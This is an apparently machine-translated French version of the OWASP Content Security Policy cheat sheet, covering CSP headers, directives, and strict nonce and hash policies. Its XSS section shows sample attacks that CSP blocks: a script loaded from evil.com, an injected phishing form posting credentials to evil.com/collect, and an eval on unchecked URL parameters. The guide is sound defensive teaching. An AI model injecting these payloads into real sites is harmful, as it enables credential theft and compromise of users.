# Content Security Policy

## Introduction

Cet article montre comment appliquer la __défense en profondeur__ côté client dans une application web. Grâce à l'en-tête Content-Security-Policy (CSP) envoyé par le serveur, le navigateur peut protéger l'utilisateur des appels dynamiques qui chargent du contenu dans la page visitée.

## Contexte

La multiplication des XSS (Cross-Site Scripting), du clickjacking et des fuites entre sites demande une sécurité pensée davantage en __défense en profondeur__.

### Défense contre les XSS

La CSP protège des XSS de plusieurs façons :

#### 1. Restreindre les scripts intégrés

Si la page ne peut pas exécuter de scripts intégrés, une attaque qui injecte

```html
<script>document.body.innerHTML='defaced'</script>
```

 ne marchera pas.

#### 2. Restreindre les scripts distants

Si la page ne peut pas charger de scripts depuis n'importe quel serveur, il en va de même pour une attaque qui injecte

```html
<script src="https://evil.com/hacked.js"></script>
```

ne marchera pas.

#### 3. Restreindre le JavaScript dangereux

Si la page ne peut pas exécuter de fonctions qui transforment du texte en JavaScript, comme `eval`, le site est protégé de vulnérabilités comme celle-ci :

```js
// A Simple Calculator
var op1 = getUrlParameter("op1");
var op2 = getUrlParameter("op2");
var sum = eval(`${op1} + ${op2}`);
console.log(`The sum is: ${sum}`);
```

#### 4. Restreindre l'envoi de formulaires

En limitant les destinations possibles des formulaires HTML de votre site, vous rendez inutile l'injection de formulaires d'hameçonnage.

```html
<form method="POST" action="https://evil.com/collect">
<h3>Session expired! Please login again.</h3>
<label>Username</label>
<input type="text" name="username"/>

<label>Password</label>
<input type="password" name="pass"/>

<input type="Submit" value="Login"/>
</form>
```

#### 5. Restreindre les objets

En limitant la balise HTML [object](https://developer.mozilla.org/en-US/docs/Web/HTML/Element/object), vous empêchez aussi un attaquant d'injecter du Flash, du Java ou d'autres exécutables anciens dans la page.

### Défense contre l'encadrement de page

Des attaques comme le clickjacking et certaines attaques par canal auxiliaire du navigateur (xs-leaks) demandent qu'un site malveillant charge le site visé dans un cadre.

On utilisait autrefois l'en-tête `X-Frame-Options`, désormais remplacé par la directive CSP `frame-ancestors`.

### Défense en profondeur

Une CSP forte apporte une __seconde couche__ de protection efficace contre plusieurs vulnérabilités, surtout les XSS. Elle n'empêche pas une application de *contenir* des vulnérabilités, mais peut les rendre bien plus difficiles à exploiter.

Même sur un site entièrement statique, qui n'accepte aucune entrée, une CSP peut imposer l'[intégrité des sous-ressources (SRI)](https://developer.mozilla.org/en-US/docs/Web/Security/Subresource_Integrity). Cela aide à bloquer du code malveillant si l'un des sites tiers qui hébergent des fichiers JavaScript (comme des scripts d'analyse) est compromis.

Pour autant, la CSP __ne doit pas__ être la seule défense contre les XSS. Continuez à suivre de bonnes pratiques de développement, comme celles de la fiche [Cross-Site Scripting Prevention Cheat Sheet](cross-site-scripting-prevention.md), puis ajoutez la CSP par-dessus comme couche supplémentaire.

## Transmettre la politique

Il existe trois façons de fournir une Content Security Policy.

### 1. En-tête Content-Security-Policy

Envoyez un en-tête de réponse HTTP Content-Security-Policy depuis votre serveur web.

```text
Content-Security-Policy: ...
```

C'est la méthode à préférer : elle prend en charge toutes les fonctions de la CSP. Envoyez-le dans toutes les réponses HTTP, pas seulement la page d'accueil.

C'est un en-tête standard du W3C, pris en charge par Firefox 23+, Chrome 25+ et Opera 19+

### 2. En-tête Content-Security-Policy-Report-Only

Avec `Content-Security-Policy-Report-Only`, vous envoyez une CSP qui n'est pas appliquée.

```text
Content-Security-Policy-Report-Only: ...
```

Les violations sont quand même affichées dans la console et envoyées à un point de collecte si les directives `report-to` et `report-uri` sont utilisées.

C'est aussi un en-tête standard du W3C, pris en charge par Firefox 23+, Chrome 25+ et Opera 19+. La politique ne bloque rien (« fail open ») et un rapport est envoyé à l'URL indiquée par la directive `report-uri` (ou la plus récente `report-to`). On s'en sert souvent avant de passer la CSP en mode bloquant (« fail closed »)

Un site peut utiliser à la fois `Content-Security-Policy` et `Content-Security-Policy-Report-Only` sans aucun problème. On peut par exemple avoir une politique `Report-Only` stricte (pour collecter beaucoup de rapports) et une politique appliquée plus souple (pour ne rien casser).

### 3. Balise meta Content-Security-Policy

Vous ne pouvez parfois pas utiliser l'en-tête, par exemple si vos fichiers HTML sont sur un CDN dont vous ne contrôlez pas les en-têtes.

Vous pouvez alors utiliser une balise meta `http-equiv` dans le HTML, comme ceci :

```html
<meta http-equiv="Content-Security-Policy" content="...">
```

Presque tout fonctionne, y compris les défenses complètes contre les XSS. En revanche, vous n'aurez ni la [protection contre l'encadrement](https://developer.mozilla.org/en-US/docs/Web/HTTP/Headers/Content-Security-Policy/frame-ancestors), ni le [bac à sable](https://developer.mozilla.org/en-US/docs/Web/HTTP/Headers/Content-Security-Policy/sandbox), ni le [point de collecte des violations](https://developer.mozilla.org/en-US/docs/Web/HTTP/Headers/Content-Security-Policy/report-to).

### ATTENTION

__N'utilisez PAS__ `X-Content-Security-Policy` ni `X-WebKit-CSP`. Leurs implémentations sont obsolètes (depuis Firefox 23 et Chrome 25), limitées, incohérentes et très boguées.

## Types de CSP (granulaire, par liste d'autorisation, ou stricte)

À l'origine, on construisait une CSP avec des listes d'autorisation définissant les contenus et les sources permis dans la page.

La pratique conseillée aujourd'hui est une CSP « stricte », bien plus facile à déployer et plus sûre, car moins facile à contourner.

## CSP stricte

On crée une CSP stricte avec quelques-unes des [directives de chargement listées plus bas](#fetch-directives) et l'un de ces deux mécanismes :

- Par nonce
- Par empreinte (hash)

La directive `strict-dynamic` peut aussi faciliter la mise en place d'une CSP stricte.

Les parties suivantes donnent les bases de ces mécanismes, mais nous conseillons vivement de suivre les instructions détaillées et méthodiques de Google :

__[Mitigate cross-site scripting (XSS) with a strict Content Security Policy (CSP)](https://web.dev/strict-csp/)__

### Par nonce

Un nonce est une valeur aléatoire unique, à usage unique, générée pour chaque réponse HTTP et ajoutée à l'en-tête Content-Security-Policy :

```js
const nonce = uuid.v4();
scriptSrc += ` 'nonce-${nonce}'`;
```

Vous passez ensuite ce nonce à votre vue (ce qui demande un HTML non statique) et affichez des balises script de ce type :

```html
<script nonce="<%= nonce %>">
    ...
</script>
```

#### Attention

__Ne créez pas__ de middleware qui remplace toutes les balises script par « script nonce=... » : les scripts injectés par un attaquant recevraient aussi le nonce. Il faut un vrai moteur de modèles HTML.

### Empreintes (hash)

Quand des scripts intégrés sont nécessaires, `script-src 'hash_algo-hash'` permet aussi de n'autoriser que certains scripts.

```text
Content-Security-Policy: script-src 'sha256-V2kaaafImTjn8RQTWZmF4IfGfQ7Qsqsw9GWaFjzFNPg='
```

Pour obtenir l'empreinte, cherchez dans les outils de développement de Google Chrome une violation de ce type :

> ❌ Refused to execute inline script because it violates the following Content Security Policy directive: "..." Either the 'unsafe-inline' keyword, a hash (__'sha256-V2kaaafImTjn8RQTWZmF4IfGfQ7Qsqsw9GWaFjzFNPg='__), or a nonce...

Vous pouvez aussi utiliser ce [générateur d'empreintes](https://report-uri.com/home/hash). Voici un très bon [exemple](https://csp.withgoogle.com/docs/faq.html#static-content) d'usage.

#### Note

Les empreintes peuvent être une approche risquée. Si vous changez *quoi que ce soit* dans la balise script (même un espace), par exemple en reformatant le code, l'empreinte change et le script ne s'exécute plus.

### strict-dynamic

La directive `strict-dynamic` s'utilise dans une CSP stricte, avec des empreintes ou des nonces.

Si un script avec la bonne empreinte ou le bon nonce crée d'autres éléments du DOM et y exécute du JS, `strict-dynamic` dit au navigateur de leur faire confiance aussi, sans ajouter de nonce ou d'empreinte à chacun.

`strict-dynamic` relève de la CSP de niveau 3, très largement prise en charge par les navigateurs modernes.

Pour plus de détails, voir l'[usage de strict-dynamic](https://w3c.github.io/webappsec-csp/#strict-dynamic-usage).

## Les directives CSP en détail

Plusieurs types de directives permettent un contrôle fin des politiques. Une politique non stricte trop fine ou trop permissive risque toutefois d'être contournée et de perdre son effet.

### Directives de chargement

Elles indiquent au navigateur les emplacements de confiance d'où charger les ressources.

La plupart ont une [liste de repli définie par le w3](https://www.w3.org/TR/CSP3/#directive-fallback-list). On peut ainsi contrôler finement la source des scripts, images, fichiers, etc.

- `child-src` contrôle les contextes de navigation imbriqués et les contextes d'exécution des workers.
- `connect-src` contrôle les requêtes fetch, XHR, eventsource, beacon et les connexions websocket.
- `font-src` indique d'où charger les polices.
- `img-src` indique d'où charger les images.
- `manifest-src` indique d'où charger les manifestes d'application.
- `media-src` indique d'où charger les vidéos, les sons et les pistes de texte.
- `prefetch-src` indique d'où précharger des ressources.
- `object-src` indique d'où charger les plugins.
- `script-src` indique d'où un script peut être exécuté. C'est la directive de repli des autres directives de script.
    - `script-src-elem` contrôle l'origine des requêtes et des blocs de script exécutés.
    - `script-src-attr` contrôle l'exécution des gestionnaires d'événements.
- `style-src` contrôle l'origine des styles appliqués au document : éléments `<link>`, règles `@import` et requêtes issues d'un en-tête de réponse HTTP `Link`.
    - `style-src-elem` contrôle les styles, sauf les attributs intégrés.
    - `style-src-attr` contrôle les attributs de style.
- `default-src` est la directive de repli des autres directives de chargement. Une directive indiquée n'hérite de rien ; une directive absente reprend la valeur de `default-src`.

### Directives de document

Elles renseignent le navigateur sur les propriétés du document auquel s'appliquent les politiques.

- `base-uri` indique les URL possibles pour l'élément `<base>`.
- `plugin-types` limite les types de ressources chargeables dans le document (*par exemple* `application/pdf`). 3 règles s'appliquent aux éléments concernés, `<embed>` et `<object>` :
    - L'élément doit déclarer explicitement son type.
    - Le type de l'élément doit correspondre au type déclaré.
    - La ressource de l'élément doit correspondre au type déclaré.
- `sandbox` limite les actions de la page, comme l'envoi de formulaires.
    - Ne s'applique qu'avec l'en-tête `Content-Security-Policy`.
    - Sans valeur, la directive active toutes les restrictions du bac à sable. `Content-Security-Policy: sandbox;`
    - [Sandbox syntax](https://developer.mozilla.org/en-US/docs/Web/HTTP/Headers/Content-Security-Policy/sandbox#Syntax)

### Directives de navigation

Elles indiquent au navigateur vers où le document peut naviguer, ou depuis où il peut être intégré.

- `form-action` limite les URL vers lesquelles les formulaires peuvent être envoyés.
- `frame-ancestors` limite les URL qui peuvent intégrer la ressource dans un élément `<frame>`, `<iframe>`, `<object>`, `<embed>` ou `<applet>`.
    - Placée dans une balise `<meta>`, cette directive est ignorée.
    - Cette directive ne se replie pas sur `default-src`.
    - Elle rend `X-Frame-Options` obsolète, et les navigateurs ignorent alors ce dernier.

### Directives de rapport

Elles envoient les violations vers des emplacements précis. Elles ne servent à rien seules et dépendent d'autres directives.

- `report-to` (CSP niveau 3, avec la [Reporting API](https://developer.mozilla.org/en-US/docs/Web/API/Reporting_API)) est la directive de rapport __principale et actuelle__. Elle désigne un nom de groupe défini dans l'en-tête `Reporting-Endpoints` (ou l'ancien `Report-To`), qui contient une liste de points de collecte au format JSON.
    - [MDN report-to documentation](https://developer.mozilla.org/en-US/docs/Web/HTTP/Headers/Content-Security-Policy/report-to)
- `report-uri` est __obsolète__ depuis la CSP de niveau 3, au profit de `report-to`. Elle prend l'URI où envoyer les rapports.
    - Format : `Content-Security-Policy: report-uri https://example.com/csp-reports`

Pour la compatibilité, déclarez les deux. Un navigateur qui gère `report-to` l'utilise et ignore `report-uri` ; un navigateur plus ancien se replie sur `report-uri`. Quand vous n'avez plus à prendre en charge les anciens navigateurs, retirez `report-uri`.

### Sources spéciales

| Valeur | Description |
|------------------|-----------------------------------------------------------------------------|
| 'none' | Aucune URL ne correspond. |
| 'self' | Désigne le site d'origine, avec le même schéma et le même port. |
| 'unsafe-inline' | Autorise les scripts ou styles intégrés. |
| 'unsafe-eval' | Autorise eval dans les scripts. |

Pour mieux comprendre les sources, voir les [listes de sources du w3c](https://w3c.github.io/webappsec-csp/#framework-directive-source-list).

## Exemples de politiques CSP

### Politique stricte

Elle protège des XSS stockées et réfléchies classiques, et d'une partie des XSS DOM. C'est l'objectif idéal de toute équipe qui met en place une CSP.

Comme indiqué plus haut, Google fournit des [instructions](https://web.dev/strict-csp) détaillées et méthodiques pour créer une CSP stricte.

D'après ces instructions, l'une de ces deux politiques convient :

#### Politique stricte par nonce

```text
Content-Security-Policy:
  script-src 'nonce-{RANDOM}' 'strict-dynamic';
  object-src 'none';
  base-uri 'none';
```

#### Politique stricte par empreinte

```text
Content-Security-Policy:
  script-src 'sha256-{HASHED_INLINE_SCRIPT}' 'strict-dynamic';
  object-src 'none';
  base-uri 'none';
```

### Politique de base, non stricte

Elle convient quand une politique stricte est impossible. Elle empêche l'encadrement et l'envoi de formulaires depuis d'autres sites. Elle n'autorise que les ressources du domaine d'origine pour toutes les directives par défaut, et bloque les scripts et styles intégrés.

Si votre application fonctionne avec ces restrictions, elle réduit fortement la surface d'attaque et marche avec la plupart des navigateurs modernes.

La politique la plus simple suppose que :

- Toutes les ressources sont hébergées sur le domaine du document.
- Il n'y a ni script ou style intégré, ni eval.
- Aucun autre site n'a besoin d'encadrer le vôtre.
- Aucun formulaire n'est envoyé vers un site externe.

```text
Content-Security-Policy: default-src 'self'; frame-ancestors 'self'; form-action 'self';
```

Pour aller plus loin, on peut appliquer ceci :

```text
Content-Security-Policy: default-src 'none'; script-src 'self'; connect-src 'self'; img-src 'self'; style-src 'self'; frame-ancestors 'self'; form-action 'self';
```

Cette politique autorise les images, scripts, AJAX et CSS de la même origine, et bloque toute autre ressource (objet, cadre, média, etc.).

### Passer les requêtes non sécurisées en HTTPS

Si vous passez de HTTP à HTTPS, cette directive envoie toutes les requêtes en HTTPS, sans retour possible à HTTP :

```text
Content-Security-Policy: upgrade-insecure-requests;
```

### Empêcher l'encadrement (clickjacking, fuites entre sites)

- Pour interdire tout encadrement de votre contenu :
    - `Content-Security-Policy: frame-ancestors 'none';`
- Pour autoriser le site lui-même :
    - `Content-Security-Policy: frame-ancestors 'self';`
- Pour autoriser un domaine de confiance :
    - `Content-Security-Policy: frame-ancestors trusted.com;`

### Remanier le code intégré

Quand les directives `default-src` ou `script-src*` sont actives, la CSP désactive par défaut tout JavaScript intégré au HTML, comme :

```javascript
<script>
var foo = "314"
<script>
```

Déplacez ce code dans un fichier JavaScript séparé ; la page contient alors :

```javascript
<script src="app.js">
</script>
```

Et `app.js` contient le code `var foo = "314"`.

La restriction s'applique aussi aux `inline event handlers` (gestionnaires d'événements intégrés) : la construction suivante est donc bloquée par la CSP :

```html
<button id="button1" onclick="doSomething()">
```

Remplacez-la par des appels à `addEventListener` :

```javascript
document.getElementById("button1").addEventListener('click', doSomething);
```

## Références

- [Strict CSP](https://web.dev/strict-csp)
- [CSP Level 3 W3C](https://www.w3.org/TR/CSP3/)
- [Content-Security-Policy](https://content-security-policy.com/)
- [MDN CSP](https://developer.mozilla.org/en-US/docs/Web/HTTP/Headers/Content-Security-Policy)
- [CSP Wikipedia](https://en.wikipedia.org/wiki/Content_Security_Policy)
- [CSP CheatSheet by Scott Helme](https://scotthelme.co.uk/csp-cheat-sheet/)
- [Breaking Bad CSP](https://www.slideshare.net/LukasWeichselbaum/breaking-bad-csp)
- [CSP A Successful Mess Between Hardening And Mitigation](https://speakerdeck.com/lweichselbaum/csp-a-successful-mess-between-hardening-and-mitigation)
- [Content Security Policy Guide on AppSec Monkey](https://www.appsecmonkey.com/blog/content-security-policy-header/)
- Générateur de CSP : [Chrome](https://chrome.google.com/webstore/detail/content-security-policy-c/ahlnecfloencbkpfnpljbojmjkfgnmdc)/[Firefox](https://addons.mozilla.org/en-US/firefox/addon/csp-generator/)
- [CSP evaluator](https://csp-evaluator.withgoogle.com/)

---

- Source : [OWASP Cheat Sheet Series, Content Security Policy](https://cheatsheetseries.owasp.org/cheatsheets/Content_Security_Policy_Cheat_Sheet.html)
- Auteurs : contributeurs de l'OWASP Cheat Sheet Series
- Licence : [CC BY-SA 4.0](https://creativecommons.org/licenses/by-sa/4.0/)
- Modifications : images retirées, liens relatifs réécrits, texte traduit automatiquement en français. Traduction non officielle, partagée sous la même licence.
